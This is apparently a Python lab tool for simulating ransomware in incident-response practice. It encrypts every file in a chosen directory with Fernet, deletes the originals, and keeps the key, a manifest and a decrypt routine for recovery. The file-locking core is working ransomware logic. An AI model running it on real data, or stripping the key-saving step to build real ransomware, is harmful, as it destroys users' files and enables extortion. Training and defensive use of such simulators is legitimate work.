# =============================================
# RANSOMWARE SIMULATION TOOL
# Para sa controlled lab environment lamang
# Practice incident response at decryption
# =============================================

import os
import sys
import json
import datetime

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", ".."))

from core.pentest_logger import PentestLogger
from cryptography.fernet import Fernet

EXTENSION = ".locked"
MANIFEST = "ransom_manifest.json"


def simulate_ransomware(target_dir: str, key_file: str = None, logger=None):
    """Encrypt files in target directory (simulation)."""
    key = Fernet.generate_key()
    fernet = Fernet(key)

    encrypted_files = []
    skipped = []

    for root, dirs, files in os.walk(target_dir):
        for fname in files:
            fpath = os.path.join(root, fname)
            if fpath.endswith(EXTENSION) or fname == MANIFEST:
                skipped.append(fpath)
                continue
            try:
                with open(fpath, "rb") as f:
                    data = f.read()

                encrypted = fernet.encrypt(data)
                out_path = fpath + EXTENSION

                with open(out_path, "wb") as f:
                    f.write(encrypted)

                os.remove(fpath)
                encrypted_files.append({"original": fpath, "encrypted": out_path})
                if logger:
                    logger.success(f"Locked: {fpath}")
            except Exception as e:
                if logger:
                    logger.error(f"Failed: {fpath} — {e}")

    # Save manifest for decryption
    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    if key_file is None:
        key_file = os.path.join(target_dir, f"lab_key_{timestamp}.key")

    with open(key_file, "wb") as f:
        f.write(key)

    manifest_path = os.path.join(target_dir, MANIFEST)
    manifest = {
        "timestamp": timestamp,
        "key_file": key_file,
        "encrypted_count": len(encrypted_files),
        "skipped_count": len(skipped),
        "files": encrypted_files,
    }
    with open(manifest_path, "w") as f:
        json.dump(manifest, f, indent=2)

    if logger:
        logger.info(f"Encryption complete: {len(encrypted_files)} files locked")
        logger.info(f"Key saved: {key_file}")
        logger.info(f"Manifest saved: {manifest_path}")

    return key_file, len(encrypted_files)


def decrypt_ransomware(target_dir: str, key_file: str, logger=None):
    """Decrypt files using saved key (recovery simulation)."""
    if not os.path.isfile(key_file):
        if logger:
            logger.error(f"Key file not found: {key_file}")
        return 0

    with open(key_file, "rb") as f:
        key = f.read()

    fernet = Fernet(key)
    decrypted_count = 0

    for root, dirs, files in os.walk(target_dir):
        for fname in files:
            fpath = os.path.join(root, fname)
            if not fpath.endswith(EXTENSION):
                continue
            try:
                with open(fpath, "rb") as f:
                    data = f.read()

                decrypted = fernet.decrypt(data)
                out_path = fpath[: -len(EXTENSION)]

                with open(out_path, "wb") as f:
                    f.write(decrypted)

                os.remove(fpath)
                decrypted_count += 1
                if logger:
                    logger.success(f"Unlocked: {out_path}")
            except Exception as e:
                if logger:
                    logger.error(f"Failed to decrypt: {fpath} — {e}")

    # Remove manifest
    manifest_path = os.path.join(target_dir, MANIFEST)
    if os.path.exists(manifest_path):
        os.remove(manifest_path)

    if logger:
        logger.info(f"Decryption complete: {decrypted_count} files restored")

    return decrypted_count


def interactive_mode():
    logger = PentestLogger("ransomware_sim")

    print("""
    ╔══════════════════════════════════════════╗
    ║     RANSOMWARE SIMULATOR (LAB ONLY)      ║
    ║     Practice Incident Response            ║
    ╚══════════════════════════════════════════╝
    """)

    print("  [1] Simulate ransomware (encrypt)")
    print("  [2] Decrypt (recover files)")
    print("  [0] Back")

    choice = input("\n  Select: ").strip()

    if choice == "1":
        path = input("  Target directory: ").strip().strip('"')
        if not os.path.isdir(path):
            logger.error(f"Directory not found: {path}")
            return

        confirm = input(f"  Lock all files in: {path}? (yes/no): ").strip().lower()
        if confirm != "yes":
            logger.warning("Aborted by user")
            return

        key_file, count = simulate_ransomware(path, logger=logger)
        print(f"\n  [RANSOM NOTE] Your files have been locked!")
        print(f"  Pay 0.00 BTC to recover (just kidding)")
        print(f"  Key file: {key_file}")
        print(f"  Files locked: {count}")

    elif choice == "2":
        path = input("  Target directory: ").strip().strip('"')
        key = input("  Key file path: ").strip().strip('"')
        if not os.path.isdir(path):
            logger.error(f"Directory not found: {path}")
            return
        count = decrypt_ransomware(path, key, logger)
        print(f"\n  Files recovered: {count}")

    logger.save_report()


if __name__ == "__main__":
    interactive_mode()
